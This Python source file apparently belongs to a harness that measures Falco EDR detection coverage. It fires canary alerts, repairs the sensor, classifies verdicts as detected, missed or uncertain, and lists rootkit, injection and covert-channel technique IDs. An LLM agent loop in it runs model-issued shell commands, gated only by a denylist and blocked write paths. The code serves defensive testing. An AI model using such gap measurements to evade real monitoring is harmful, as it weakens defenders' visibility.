def _first_event_time(log_text: str, needle: str = ""):
    """`time` of the first JSON event line in log_text (matching needle, if given)."""
    for line in (log_text or "").splitlines():
        if needle and needle not in line:
            continue
        try:
            t = json.loads(line).get("time")
        except Exception:
            continue
        if isinstance(t, str):
            return t
    return None


def _parse_event_time(value):
    """Falco's JSON `time` (e.g. 2026-12-15T07:24:20.737123456+0000) -> aware datetime."""
    m = re.match(r"^(\d{4}-\d{2}-\d{2}T\d{2}:\d{2}:\d{2})(?:\.(\d{1,9}))?"
                 r"(Z|[+-]\d{2}:?\d{2})?$", value or "")
    if not m:
        return None
    frac = (m.group(2) or "")[:6].ljust(6, "0")
    try:
        dt = datetime.fromisoformat(f"{m.group(1)}.{frac}+00:00")
    except ValueError:
        return None
    off = m.group(3)
    if off and off not in ("Z", "+0000", "+00:00"):
        sign = 1 if off[0] == "+" else -1
        dt -= sign * timedelta(hours=int(off[1:3]), minutes=int(off[-2:]))
    return dt


def _fmt_duration(seconds: float) -> str:
    a = abs(seconds)
    if a >= 3600:
        return f"{a / 3600:.1f}h"
    if a >= 60:
        return f"{a / 60:.1f}min"
    return f"{a:.0f}s"


# ── telemetry file access ────────────────────────────────────────────────────

def _telemetry_size(telemetry_file: str):
    """Current size of the telemetry file, or None when it cannot be read here."""
    try:
        return os.path.getsize(telemetry_file)
    except OSError:
        return None


def _telemetry_chunk(telemetry_file: str, offset):
    """(bytes appended since `offset`, new offset). A file that shrank was
    rotated: read it from the start instead."""
    try:
        with open(telemetry_file, "rb") as f:
            size = os.fstat(f.fileno()).st_size
            if offset is not None and size < offset:
                offset = 0
            f.seek(offset or 0)
            data = f.read(4_000_000)
    except OSError:
        return b"", offset
    return data, (offset or 0) + len(data)


def _telemetry_since(telemetry_file: str, offset, limit: int = 2_000_000) -> str:
    """Every alert appended to the telemetry file since `offset` — not just the
    last 100 lines, which a busy sensor overwrites in seconds."""
    out, pos = [], offset
    for _ in range(8):
        chunk, pos = _telemetry_chunk(telemetry_file, pos)
        if not chunk:
            break
        out.append(chunk)
        if sum(len(c) for c in out) >= limit:
            break
    return b"".join(out).decode("utf-8", "replace")


# ── sensor health: canary, repair, verdict ───────────────────────────────────

def _canary(edr: str, window_s: float) -> dict:
    """Run a harmless grep whose argv carries a unique marker and wait up to
    `window_s` for Falco to append its canary alert to the telemetry file.

    The marker is only ever read back from a file, so no scanner can trigger the
    canary rule on its own command line. Returns {found, latency_s, skew_s}:
    latency_s is how long the alert took to arrive, skew_s how far Falco's event
    clock sits behind wall clock (None when the alert carries no readable time).
    """
    import shlex, uuid
    profile = EDR_PROFILES.get(edr, {})
    telemetry_file = profile.get("telemetry_file", "")
    marker = f"EDR_PIPELINE_CANARY_{uuid.uuid4().hex[:12]}"
    marker_file = Path(f"/tmp/.edr-pipeline-marker-{uuid.uuid4().hex}")
    marker_file.write_text(marker, encoding="utf-8")
    try:
        offset = _telemetry_size(telemetry_file) if telemetry_file else None
        canary_at = datetime.now(timezone.utc)
        t0 = time.monotonic()
        run_host_cmd(
            f"grep -F {shlex.quote(marker)} {shlex.quote(str(marker_file))} "
            ">/dev/null",
            timeout=5,
        )
        line = None
        if offset is not None:
            data, pos = b"", offset
            while True:
                chunk, pos = _telemetry_chunk(telemetry_file, pos)
                data += chunk
                line = next((ln for ln in data.splitlines() if marker.encode() in ln), None)
                if line is not None or time.monotonic() - t0 >= window_s:
                    break
                time.sleep(0.5)
        else:
            # No read access to the file from here: scan the log delta with a
            # separate process, exactly as the measure stage does.
            size_text = run_host_cmd(
                f"stat -c %s {shlex.quote(telemetry_file)} 2>/dev/null || echo unavailable"
            ) if telemetry_file else "unavailable"
            try:
                base = int(size_text.strip().splitlines()[-1])
            except (ValueError, IndexError):
                base = None
            scan_cmd = (
                "python3 -c 'import sys; marker=open(sys.argv[1], "
                "encoding=\"utf-8\").read(); "
                "sys.stdout.writelines(line for line in sys.stdin if marker in line)' "
                f"{shlex.quote(str(marker_file))}"
            )
            text = ""
            while True:
                if base is not None:
                    text = run_host_cmd(
                        f"tail -c +{base + 1} {shlex.quote(telemetry_file)} "
                        f"2>/dev/null | {scan_cmd}",
                        timeout=15,
                    )
                else:
                    text = capture_log_snapshot(edr)
                if marker in text or time.monotonic() - t0 >= window_s:
                    break
                time.sleep(1)
            line = next((ln for ln in text.splitlines() if marker in ln), None)
    finally:
        marker_file.unlink(missing_ok=True)
    res = {"found": line is not None,
           "latency_s": round(time.monotonic() - t0, 1), "skew_s": None}
    if line is not None:
        try:
            event_time = _parse_event_time(json.loads(line).get("time"))
        except Exception:
            event_time = None
        if event_time is not None:
            res["skew_s"] = round((canary_at - event_time).total_seconds(), 1)
    return res


def _classify(probe: dict) -> str:
    """ok → reports promptly with its clock on wall time; slow → late alerts;
    degraded → clock hours off (survived a suspend); blind → no alert at all."""
    if not probe.get("found"):
        return "blind"
    skew = probe.get("skew_s")
    if skew is not None and abs(skew) > SENSOR_CLOCK_SKEW_MAX_S:
        return "degraded"
    if (probe.get("latency_s") or 0) > CANARY_LATENCY_WARN_S:
        return "slow"
    return "ok"


def _describe(probe: dict, status: str) -> str:
    if status == "blind":
        return f"the canary alert never reached the telemetry file (waited {probe.get('latency_s')}s)"
    if status == "degraded":
        skew = probe.get("skew_s") or 0
        return (f"Falco's event clock is {_fmt_duration(skew)} "
                f"{'behind' if skew > 0 else 'ahead of'} wall clock")
    return f"the canary alert took {probe.get('latency_s')}s to arrive"


def _restart_sensor(telemetry_file: str, rotate: bool) -> dict:
    """Stop the Falco container, optionally rotate its telemetry file while no
    process holds it open, and start the container again."""
    out = {"ok": False, "rotated": False, "detail": ""}
    r = run_host_cmd(f"docker stop {FALCO_CONTAINER}", timeout=60)
    if "error" in r.lower() or "no such" in r.lower():
        out["detail"] = f"docker stop failed: {r[:160]}"
        return out
    if rotate:
        try:
            os.replace(telemetry_file, telemetry_file + ".1")
            out["rotated"] = True
        except OSError as exc:
            out["detail"] = f"rotation failed: {exc}"
    r = run_host_cmd(f"docker start {FALCO_CONTAINER}", timeout=60)
    out["ok"] = not ("error" in r.lower() or "no such" in r.lower())
    if not out["ok"]:
        out["detail"] = f"docker start failed: {r[:160]}"
    return out


def _wait_sensor_ready(edr: str, timeout_s: float = 75) -> bool:
    """After a restart Falco needs a few seconds to attach its syscall source.
    Fire short canaries until one is reported — however long that one took: a
    sensor that comes back merely slow must be diagnosed as slow, not blind."""
    deadline = time.monotonic() + timeout_s
    while time.monotonic() < deadline:
        if _canary(edr, 10).get("found"):
            return True
        time.sleep(1.5)
    return False


def sensor_health(edr: str, *, reason: str,
                  window_s: float = CANARY_WINDOW_S,
                  heal: bool | None = None) -> dict:
    """Probe the sensor and, when allowed, repair it.

    Anything other than a prompt canary on wall-clock time means the sensor kept
    running across a VM suspend/resume. Restart the container (the only known
    cure), wait for it, and probe again. The result records what was found, what
    was done, and whether the sensor is usable now (`status`).
    """
    heal = HEAL_SENSOR if heal is None else heal
    profile = EDR_PROFILES.get(edr, {})
    telemetry_file = profile.get("telemetry_file", "")
    res = {"reason": reason, "telemetry_file": telemetry_file,
           "checked_at": datetime.now(timezone.utc).isoformat(),
           "status": "unknown", "found": False,
           "canary_latency_s": None, "sensor_clock_skew_s": None,
           "before": None, "restarted": False, "restart_ok": False,
           "rotated": False, "restart_reason": "", "detail": ""}
    if not telemetry_file:
        return res
    size = _telemetry_size(telemetry_file) or 0
    oversized = 0 < TELEMETRY_MAX_MB * 1_000_000 < size
    first = _canary(edr, window_s)
    status = _classify(first)
    _adopt(res, first)
    res["status"] = status
    if status != "ok":
        res["restart_reason"] = _describe(first, status)
    elif oversized:
        res["restart_reason"] = (f"telemetry file is {size / 1e9:.1f} GB "
                                 f"(limit {TELEMETRY_MAX_MB} MB)")
    if (status != "ok" or oversized) and heal:
        res["before"] = dict(first, status=status)
        print(f"  [sensor] {res['restart_reason']} — restarting {FALCO_CONTAINER}")
        rc = _restart_sensor(telemetry_file, rotate=oversized)
        res.update(restarted=True, restart_ok=rc["ok"], rotated=rc["rotated"],
                   detail=rc["detail"])
        if rc["ok"] and _wait_sensor_ready(edr):
            second = _canary(edr, window_s)
            _adopt(res, second)
            res["status"] = _classify(second)
        else:
            res.update(found=False, canary_latency_s=None, sensor_clock_skew_s=None)
            res["status"] = "blind"
    return res


def _adopt(res: dict, probe: dict):
    """Copy a canary's measurements into a health result under their report names."""
    res["found"] = probe.get("found")
    res["canary_latency_s"] = probe.get("latency_s")
    res["sensor_clock_skew_s"] = probe.get("skew_s")


def _sensor_issues(res: dict) -> list[str]:
    """Preflight lines for a sensor that is not healthy even after repair."""
    tf, status = res.get("telemetry_file", ""), res.get("status")
    again = " A restart was attempted and did not cure it." if res.get("restarted") else ""
    fix = f" Fix: docker restart {FALCO_CONTAINER}, then re-run"
    if status == "degraded":
        skew = res.get("sensor_clock_skew_s") or 0
        return [f"CRITICAL: Falco event clock is {_fmt_duration(skew)} "
                f"{'behind' if skew > 0 else 'ahead of'} wall clock — the sensor kept "
                "running across a VM suspend/resume and drops or delays its events."
                f"{fix if not again else '.'}{again}"]
    if status == "blind":
        detail = f" ({res['detail']})" if res.get("detail") else ""
        return ["CRITICAL: Falco telemetry self-test failed: the pipeline canary rule "
                "did not appear in the configured output; do not count subsequent MISS results"
                f"{fix if not again else '.'}{again}{detail}"]
    if status == "slow":
        return [f"WARNING: Falco telemetry is slow — the canary alert took "
                f"{res.get('canary_latency_s')}s to reach {tf}; the measure stage polls "
                "for ~14s per probe, so MISS verdicts may be false"]
    return []


def _sensor_notes(res: dict) -> list[str]:
    """What was repaired, for the operator: the run continues, but they should know."""
    if not res.get("restarted"):
        return []
    now = res.get("status")
    tail = (f"healthy again (canary {res.get('canary_latency_s')}s, clock "
            f"{_fmt_duration(res.get('sensor_clock_skew_s') or 0)} off)"
            if now == "ok" else f"still {now}")
    note = f"Sensor restarted — {res['restart_reason']}; now {tail}."
    if res.get("rotated"):
        note += " The old telemetry file was kept as events.json.1."
    return [note]


# ── Preflight health check (R1) ─────────────────────────────────────────────

def preflight_check(edr: str, target_os: str) -> list[str]:
    """Verify sensor health before running the pipeline. Returns blocking issues."""
    issues = []
    if target_os != "linux":
        return issues

    # 1. tracefs must be mounted (required for ftrace-based probes and tracing)
    tracefs = run_host_cmd("mount | grep tracefs")
    if "tracefs" not in tracefs:
        issues.append(
            "CRITICAL: tracefs not mounted. Fix: mount -t tracefs nodev /sys/kernel/tracing"
        )

    # 2. EDR sensor must be alive (not zombie)
    profile = EDR_PROFILES.get(edr, EDR_PROFILES.get(f"generic_{target_os}", {}))
    running_check = profile.get("running_check", "")
    if running_check:
        running = run_host_cmd(running_check)
        if not running.strip() or "not found" in running.lower():
            issues.append(f"CRITICAL: EDR sensor ({edr}) not running or not found")

    # 3. BPF subsystem accessible (many probes need this)
    bpf_check = run_host_cmd("bpftool prog list 2>&1 | head -3")
    if "permission" in bpf_check.lower() or "operation not permitted" in bpf_check.lower():
        issues.append("WARNING: bpftool access denied — run as root or with CAP_BPF")

    # 4. Falco-specific: verify sensor is live (host binary OR Docker container)
    if edr == "falco":
        falco_ver = run_host_cmd("falco --version 2>&1")
        falco_docker = run_host_cmd(
            "docker ps --format '{{.Names}} {{.Status}}' 2>/dev/null | grep -i falco"
        )
        if "not found" in falco_ver.lower() and not falco_docker.strip():
            issues.append("CRITICAL: falco not found (neither binary nor Docker container running)")
        elif falco_docker.strip() and "Up" in falco_docker:
            # Falco runs in Docker — check health via container logs
            ctr_name = falco_docker.split()[0]
            log_tail = run_host_cmd(f"docker logs {ctr_name} --tail 5 2>&1")
            if "error" in log_tail.lower() and "rule" not in log_tail.lower():
                issues.append(f"WARNING: Falco container may have errors: {log_tail[:120]}")
        elif falco_docker.strip() and "Up" not in falco_docker:
            issues.append(
                f"CRITICAL: Falco container exists but is not running: {falco_docker.strip()}"
            )
        elif "not found" not in falco_ver.lower():
            driver_check = run_host_cmd(
                "falco --version 2>&1 | grep -i 'driver\\|engine' ; "
                "ls /sys/kernel/tracing/events/syscalls/ 2>/dev/null | head -3"
            )
            if not driver_check.strip():
                issues.append(
                    "WARNING: Falco driver may not be loaded — "
                    "sensor could be blind (zombie). Check: falco-driver-loader"
                )

        # A running process is not proof that the syscall source is producing
        # events. Fire a canary; when the sensor proves degraded, restart it and
        # probe again instead of aborting (see sensor_health).
        telemetry_file = profile.get("telemetry_file", "")
        health = PREFLIGHT_HEALTH
        health.clear()
        # Rule files an interrupted run left in the sensor for testing must not
        # shape this run's verdicts.
        leftover: list = []
        if CLOSE_GAPS and _sensor_in_container():
            try:
                leftover = _remove_candidate_rules()
            except Exception as exc:
                print(f"  [preflight] could not check for leftover test rules: {exc}")
        sensor = sensor_health(edr, reason="preflight")
        health.update({k: sensor.get(k) for k in (
            "telemetry_file", "canary_latency_s", "sensor_clock_skew_s",
            "status", "restarted", "restart_ok", "rotated", "restart_reason")})
        health["notes"] = _sensor_notes(sensor)
        if leftover:
            health["notes"].append("Removed test rules an interrupted run left in the sensor: "
                                   + ", ".join(leftover))
        issues.extend(_sensor_issues(sensor))
        if sensor.get("restarted"):
            # the run's restart count is the number of log entries with this flag
            SENSOR_LOG.append({k: sensor.get(k) for k in (
                "checked_at", "reason", "before", "status", "restarted",
                "restart_ok", "rotated", "restart_reason")})

    # 5. Model backend reachable. The relay on the host dies with its session;
    #    without it every LLM stage fails and the run would only yield canned
    #    verdicts after twenty minutes of retries.
    if OPENROUTER_API_KEY and REQUIRE_LLM:
        base = OPENROUTER_BASE.rstrip("/")
        code, err = _probe_model_backend(base)
        if code != 200:
            issues.append(
                f"CRITICAL: model backend unreachable — {base}/models answered "
                f"{code or err}. Start the relay on the host (start_relay.ps1 -Action start) "
                "and check that the host has internet (EDR_REQUIRE_LLM=0 starts the run regardless)"
            )

    return issues


def _probe_model_backend(base: str, timeout: float = 15) -> tuple:
    """GET <base>/models (public, needs no key). Returns (HTTP status, error)."""
    import urllib.error, urllib.request
    try:
        with urllib.request.urlopen(f"{base}/models", timeout=timeout) as resp:
            return resp.status, ""
    except urllib.error.HTTPError as exc:
        return exc.code, ""
    except Exception as exc:
        return None, type(exc).__name__


# Techniques that can never yield a signal on a Falco/air-gapped Linux target,
# so they only ever pollute the matrix as permanent "skipped". Excluded from
# selection and from the coverage denominator. Kept in TECHNIQUE_MATRIX as
# documentation of WHY they are out of scope.
#   X-01..11          : target a fictional "X-EDR" agent (x_ maps, Go reader,
#                       EVT_BPF_LOAD) that does not exist on Falco.
#   EBPF-12,13,14,15,17: target a fictional "Aven" EDR (maps 222-230) — not Falco.
#   C2-02,05,06       : require live internet (DoH, cloud SaaS, domain fronting);
#                       the Kali lab is air-gapped, so they cannot execute at all.
# NOTE: EBPF-16 (LinkPro), EBPF-18 (Singularity, explicitly starves Falco) and
# EBPF-20 (self-hiding BPF maps) are REAL, Falco-relevant rootkit techniques and
# are deliberately NOT pruned.
NOT_APPLICABLE_IDS = {
    "X-01", "X-02", "X-03", "X-04", "X-05", "X-06",
    "X-07", "X-08", "X-09", "X-10", "X-11",
    "EBPF-12", "EBPF-13", "EBPF-14", "EBPF-15", "EBPF-17",
    "C2-02", "C2-05", "C2-06",
}

# Techniques removed by the operator because no trusted probe could confirm the
# technique was actually exercised, so the engine returned "uncertain" (not a
# real detected/missed result). They are kept in TECHNIQUE_MATRIX (not deleted)
# so they can be restored the moment a verified prebuilt probe exists for them.
REMOVED_UNCERTAIN_IDS = {
    "SNG-01", "PER-04", "ADV-03", "ADV-06", "INJ-06", "EBPF-18", "ADV-07",
}

# Techniques removed by the operator because they have no prebuilt probe, so the
# engine could only mark them "skipped" (never executed). Removed so the matrix
# shows only techniques with a real verdict (detected or missed). Reversible:
# write a verified prebuilt probe, then drop the id from this set.
REMOVED_NO_PROBE_IDS = {
    "EBPF-07", "EBPF-08", "EBPF-16", "SNG-02", "SNG-03", "SNG-04",
    "PER-01", "PER-02", "PER-03", "ADV-01", "ADV-02", "URING-02",
    "EBR-05", "EBPF-19", "EBPF-20", "INJ-07", "EVA-03", "EVA-04",
    "PER-06", "PER-07",
}

# Techniques removed because they are not meaningful against Falco specifically:
# EBPF-06 (direct syscall) does NOT evade Falco at all — Falco hooks at the kernel
# tracepoint level and sees the syscall whether or not libc is bypassed; it only
# defeats userland-hooking EDRs. C2-01/03/04/07 are payload-level NETWORK covert
# channels (DNS/IPv6/ICMP/QUIC) that a host syscall sensor cannot inspect — that
# is an IDS/NDR job, not Falco's. Validated against 2026 research (see memory).
REMOVED_NOT_FALCO_RELEVANT_IDS = {
    "EBPF-06", "C2-01", "C2-03", "C2-04", "C2-07",
}

# Everything excluded from selection, coverage denominator and matrix display.
EXCLUDED_IDS = (NOT_APPLICABLE_IDS | REMOVED_UNCERTAIN_IDS
                | REMOVED_NO_PROBE_IDS | REMOVED_NOT_FALCO_RELEVANT_IDS)


EXPECTED_ALERT_MARKERS = {
    "INJ-02": ("Write Access to Proc Mem", "Cross-process memory write path"),
    "LDR-01": ("Anonymous Executable Memory Mapping",
               "Executable Memory Protection Transition",
               "Executable memory protection enabled"),
    "INJ-08": ("Executable Shared Memory Mapping",),
    "ADV-01": ("BPF Program Load or Attach", "BPF program control operation"),
    "NET-01": ("Raw AF_PACKET Socket Creation", "AF_PACKET raw socket created"),
}


# Tokens that are too generic to tie a Falco event to a specific probe.
_CMD_STOPWORDS = {
    "tmp", "bin", "usr", "sbin", "lib", "dev", "proc", "sys", "etc", "var",
    "true", "false", "null", "echo", "cat", "bash", "sh", "sudo", "env",
    "chmod", "test", "ctl", "run", "main", "exec", "self", "fd", "mem",
    "control", "negative", "canary",
}


def _probe_identity_tokens(probe_cmd: str, probe_canary: str) -> set:
    """Unique strings that tie a Falco event to THIS probe process.

    Falco never echoes a probe's payload canary into its alert text, but it
    DOES log `proc.cmdline` and `proc.exepath`. Our probes carry the per-run
    canary in argv (e.g. `/tmp/inj08 10e00e653a`) and live under /tmp, so the
    canary and the /tmp/<name> binary path are reliable attribution keys.
    """
    tokens = set()
    if probe_canary:
        c = probe_canary.lower()
        tokens.add(c)
        tokens.add(f"xfp_{c}")
    for path in re.findall(r"/tmp/[A-Za-z0-9_.\-]+", probe_cmd or ""):
        tokens.add(path.lower())
        tokens.add(path.rsplit("/", 1)[-1].lower())
    return {t for t in tokens if len(t) >= 4 and t not in _CMD_STOPWORDS}


def _probe_attributable_alerts(probe_cmd: str, probe_canary: str,
                               log_snippet: str) -> list:
    """Return the delta Falco lines whose process is demonstrably this probe.

    Positive attribution: a line counts only if it contains one of the probe's
    identity tokens. This inherently excludes background noise (systemd/pid-1
    BPF churn, the pipeline's own grep/awk helpers) that pre-fix wrongly blocked
    every `missed` verdict.
    """
    tokens = _probe_identity_tokens(probe_cmd, probe_canary)
    if not tokens:
        return []
    hits = []
    for line in log_snippet.splitlines():
        low = line.lower()
        if any(tok in low for tok in tokens):
            hits.append(line)
    return hits


def _extract_rule_names(lines: list) -> list:
    """Pull Falco rule names from attributed lines (JSON or text output)."""
    names = []
    for line in lines:
        m = re.search(r'"rule"\s*:\s*"([^"]+)"', line)
        if m:
            names.append(m.group(1)); continue
        # Text-format output: "<time>: <Priority> <rule output text> ..."
        # The rule's output text runs until the first field list, which Falco
        # starts with either "(" (classic "...(user=%user.name ...)") or "|"
        # ("... | proc_pcmdline=..."). Capture up to whichever comes first, or
        # end-of-line when the line is truncated before any field list.
        m2 = re.search(
            r":\s*(?:Notice|Warning|Critical|Error|Alert|Emergency|"
            r"Informational|Debug)\s+(.+?)\s*(?:\(|\||$)",
            line)
        if m2 and m2.group(1).strip():
            names.append(m2.group(1).strip())
    seen, out = set(), []
    for n in names:
        if n not in seen:
            seen.add(n); out.append(n)
    return out


def _deterministic_verdict(canary_confirmed: bool,
                           attributed_lines: list,
                           attributed_rules: list,
                           miss_eligible: bool = True) -> tuple:
    """Machine-checkable coverage verdict, never the LLM.

    detected  = Falco raised a rule on the probe's OWN process.
    missed    = probe demonstrably executed (canary confirmed) yet no Falco
                rule references it — a true coverage gap.
    uncertain = we could not confirm the probe actually ran.

    Detection is proven by an *attributed alert line* (a Falco event whose own
    process is this probe), not by our ability to parse the rule's NAME out of
    that line. Some Falco outputs use a "| field=val" layout with no "(" and
    push the JSON "rule" field past the captured window, so naming can fail on a
    genuine detection — keying the verdict on attributed_lines avoids that false
    "missed" (the rule name is cosmetic, for display only).
    """
    if not canary_confirmed:
        return "uncertain", "low", "probe_execution_unconfirmed"
    if attributed_lines:
        return "detected", "high", "falco_rule_attributed_to_probe"
    if not miss_eligible:
        # Probe output carried the canary but no real exploit binary ran
        # (e.g. agent recon only) — cannot be trusted as a true bypass.
        return "uncertain", "low", "probe_not_trusted_to_exercise_technique"
    return "missed", "high", "probe_confirmed_no_attributed_alert"


def _probe_output_confirms_execution(probe_result: dict, probe_canary: str) -> bool:
    """Trust only output captured from a process this pipeline actually ran."""
    if probe_result.get("fallback"):
        return (
            probe_result.get("execution_rc") == 0
            and probe_canary in str(probe_result.get("output", ""))
        )
    for execution in probe_result.get("exec_results", []):
        if (execution.get("returncode") == 0
                and probe_canary in str(execution.get("output", ""))):
            return True
    return False


def _fallback_failure_status(fallback: dict) -> tuple[str, str]:
    """Separate a probe that could not start from one that may have partly run."""
    reason = str(fallback.get("reason") or "pre-built probe failed")
    if (fallback.get("failure_stage") == "execution"
            and fallback.get("execution_attempted")):
        output = str(fallback.get("output", "")).lower()
        rc = fallback.get("execution_rc")
        launch_error = any(marker in output for marker in (
            "command not found", "not found", "no such file or directory",
            "permission denied", "exec format error", "cannot execute",
        ))
        if rc in (126, 127) and launch_error:
            return "skipped", f"probe command could not start (rc={rc}): {reason}"
        return (
            "uncertain",
            f"{reason}; the probe command was attempted, so partial effects cannot be ruled out",
        )
    return "skipped", reason


def ollama_agent(stage: str, model: str, prompt: str, engagement: str, timeout: int = 600) -> dict:
    """Minimal exec-loop replacing the Claude CLI for the agentic probe stage.

    stage1-probe.md says 'run actual commands' — a raw generate call would only
    simulate. Protocol: one JSON action per turn,
      {"action":"exec","cmd":...} → run on host, feed output back
      {"action":"write","path":...,"content":...} → write probe source (under /tmp)
      {"action":"final","output":...,"probe_cmd":...,"canary_found":bool,...}
    Every executed command is appended to an agent transcript for audit.
    """
    convo = prompt + """

## Execution loop
You can execute commands on this host. Reply with EXACTLY ONE JSON object per turn:
{"action":"exec","cmd":"<shell command>"} — I run it and send back stdout/stderr
{"action":"write","path":"/tmp/<file>","content":"<full file content>"} — I write the file
{"action":"final","output":"<captured probe output>","probe_cmd":"<main command executed>","canary_found":true,"notes":"<observations>"}
No prose outside the JSON. Compile and run the probe, capture output, then finish with "final".
"""
    exec_results = []
    for step in range(AGENT_MAX_STEPS):
        raw = None
        for attempt in range(3):
            try:
                if OPENROUTER_API_KEY:
                    raw = openrouter_generate(convo, stage, timeout=timeout)
                else:
                    raw = ollama_generate(convo, model, stage, timeout=timeout)
                break
            except Exception as e:
                print(f"    [agent] LLM error (attempt {attempt + 1}/3): {e}")
                time.sleep(5 * (attempt + 1))
        if raw is None:
            print("    [agent] model unreachable after 3 attempts — aborting technique")
            break
        try:
            act = json.loads(raw)
        except Exception:
            convo += f"\n\n## Last reply was not valid JSON. Retry with a single action object.\n"
            continue
        action = act.get("action")
        if action == "final":
            act.setdefault("probe_cmd", "")
            act.setdefault("output", "")
            # The model's final JSON is an interpretation, not evidence. Preserve
            # the stdout/stderr and return codes captured by subprocess.run.
            act["exec_results"] = exec_results
            return act
        if action == "exec":
            cmd = act.get("cmd", "")
            if not cmd:
                convo += "\n\n## Empty cmd. Retry.\n"
                continue
            if any(b in cmd for b in _AGENT_DENYLIST):
                append_vault(engagement, "agent-transcript.log", f"[denied] {cmd}\n")
                convo += "\n\n## REFUSED (denylist). Choose a scoped alternative.\n"
                continue
            # R5: Block writes outside /tmp and probe execution dirs
            _write_patterns = (
                "> /etc/", "> /usr/", "> /var/", ">> /etc/", ">> /usr/",
                "tee /etc/", "tee /usr/", "cp /tmp/ /etc", "cp /tmp/ /usr",
            )
            if any(redir in cmd for redir in _write_patterns):
                if "/var/lib/x-edr/" not in cmd:  # allow X-EDR test writes
                    append_vault(engagement, "agent-transcript.log", f"[denied-path] {cmd}\n")
                    convo += "\n\n## REFUSED (write outside /tmp). Use /tmp/ for probe artifacts.\n"
                    continue
            print(f"    [agent exec] {cmd[:120]}")
            emit_event("exec", stage=stage, technique_id=CURRENT_TECHNIQUE.get("id"),
                       step=step + 1, cmd=cmd[:500])
            try:
                res = subprocess.run(cmd, shell=True, capture_output=True,
                                     text=True, timeout=120)
                out = ((res.stdout or "") + (res.stderr or ""))[:4000]
                rc = res.returncode
            except subprocess.TimeoutExpired:
                out, rc = "TIMEOUT after 120s", -1
            emit_event("exec_result", stage=stage,
                       technique_id=CURRENT_TECHNIQUE.get("id"),
                       step=step + 1, returncode=rc, output=out[:600])
            append_vault(engagement, "agent-transcript.log",
                         f"[rc={rc}] {cmd}\n{out}\n{'-'*60}\n")
            exec_results.append({
                "cmd": cmd[:500],
                "returncode": rc,
                "output": out,
            })
            convo += f"\n\n## Command result (rc={rc})\n{out}\n\nYour next action (one JSON object):"
        elif action == "write":
            path, content = act.get("path", ""), act.get("content", "")
            if path.startswith("/tmp/") and content:
                Path(path).write_text(content)
                append_vault(engagement, "agent-transcript.log",
                             f"[write] {path} ({len(content)}B)\n")
                convo += f"\n\n## File written: {path}\nYour next action (one JSON object):"
            else:
                convo += "\n\n## REFUSED write outside /tmp/. Retry.\n"
        else:
            convo += f"\n\n## Unknown action {action!r}. Use exec, write or final.\n"
    return {"action": "final", "output": "", "probe_cmd": "",
            "exec_results": exec_results,
            "notes": f"agent aborted after {AGENT_MAX_STEPS} steps without final",
            "no_output": True}


def run_stage(stage: str, engagement: str, context: dict) -> dict:
    model = STAGE_MODELS[stage]
    stage_idx = STAGE_ORDER.index(stage)
    stage_file = STAGES_DIR / f"stage{stage_idx}-{stage}.md"
    instructions = stage_file.read_text() if stage_file.exists() else f"# {stage.upper()} stage\nNo instructions found."

    # Cheap stages (Haiku) get a compressed prompt to cut input tokens.
    # Expensive stages (rootcause/report) keep the full context for synthesis quality.
    # The report is one call per run and must see every technique: a cut-off
    # record made the model invent counts (see run_report_stage). The explain
    # stage must see the evidence, the loaded rules and the usable fields.
    _cheap = stage in ("surface", "probe", "measure")
    _rich = stage in ("rootcause", "report")
    _state_limit    = 400  if _cheap else 1500
    _prior_limit    = 600  if _cheap else (9000 if _rich else 1200)
    _surface_limit  = 400  if _cheap else (9000 if stage == "rootcause" else 800)

    prompt = f"""{instructions}

---
## Engagement: {engagement}
## EDR under test: {context.get('edr', 'unknown')}
## Target OS: {context.get('os', 'unknown')}
## Technique under test (if applicable)
{json.dumps(context.get('technique', {}), indent=2)}

## Current state.md
{context.get('state', '')[:_state_limit]}

## Deadends
{context.get('deadends', '')[:400]}

## Prior stage output
{context.get('prior_output', '')[:_prior_limit]}

## EDR surface info
{context.get('surface_info', '')[:_surface_limit]}
"""

    display_model = OPENROUTER_MODEL if OPENROUTER_API_KEY else model
    print(f"  [stage:{stage}] model={display_model} tokens~{len(prompt)//4}")
    emit_event("stage", stage=stage, model=display_model,
               technique_id=CURRENT_TECHNIQUE.get("id"),
               prompt_tokens_est=len(prompt) // 4)

    # WRN-7B is less instruction-faithful than Haiku/Sonnet. JSON mode (format=json)
    # handles most parse issues; 3 retries for every stage — the old cheap/expensive
    # retry split existed to save API cost, which no longer applies to a local model.
    max_attempts = 3
    parsed = {"parse_error": True}
    for attempt in range(max_attempts):
        try:
            if stage == "probe":
                # Probe is the agentic stage ("run actual commands", stage1-probe.md)
                return ollama_agent(stage, model, prompt, engagement)
            if OPENROUTER_API_KEY:
                raw = openrouter_generate(prompt, stage, timeout=STAGE_TIMEOUT.get(stage, 120))
            else:
                raw = ollama_generate(prompt, model, stage)
            parsed = extract_json(raw)
            parsed["_raw"] = raw        # the whole answer: a stage may carry more than JSON
            if parsed.get("parse_error") and LLM_METRICS:
                LLM_METRICS[-1]["parse_error"] = True
            if not parsed.get("parse_error"):
                return parsed
        except Exception as e:
            print(f"  [stage:{stage}] ERROR: {e}")
        if attempt < max_attempts - 1:
            print(f"  [stage:{stage}] retry (attempt {attempt+1})…")
    return parsed


# ── surface stage (once per engagement) ───────────────────────────────────────

def run_surface_stage(engagement: str, edr: str, target_os: str) -> dict:
    """Enumerate EDR artifacts: BPF maps/programs, kernel modules, callbacks."""
    profile = EDR_PROFILES.get(edr, EDR_PROFILES.get(f"generic_{target_os}", {}))

    # Aven fdinfo commands need to read /proc/<aven_pid>/fd which is root-owned
    needs_sudo = (edr == "aven")

    surface_data = {}
    if target_os == "linux":
        surface_data["maps"]    = run_host_cmd(profile.get("maps_enum", "bpftool map list 2>/dev/null"), sudo=needs_sudo)
        surface_data["progs"]   = run_host_cmd(profile.get("progs_enum", "bpftool prog list 2>/dev/null"), sudo=needs_sudo)
        surface_data["running"] = run_host_cmd(profile.get("running_check", ""))
        surface_data["kernel"]  = run_host_cmd("uname -r")
        surface_data["caps"]    = run_host_cmd("cat /proc/self/status | grep Cap")
        # For Aven: also include the known_maps static analysis
        if edr == "aven":
            surface_data["known_maps"] = profile.get("known_maps", {})
    else:
        surface_data["running"]  = run_host_cmd(profile.get("running_check", ""))
        surface_data["callbacks"]= run_host_cmd(profile.get("callbacks_enum", ""))
        surface_data["os_ver"]   = run_host_cmd("cmd /c ver 2>nul || echo unknown")

    context = {
        "edr": edr,
        "os": target_os,
        "state": read_vault(engagement, "state.md"),
        "deadends": read_vault(engagement, "Deadends.md"),
        "technique": {},
        "prior_output": json.dumps(surface_data),
        "surface_info": "",
    }
    result = run_stage("surface", engagement, context)
    result["raw_surface"] = surface_data
    return result


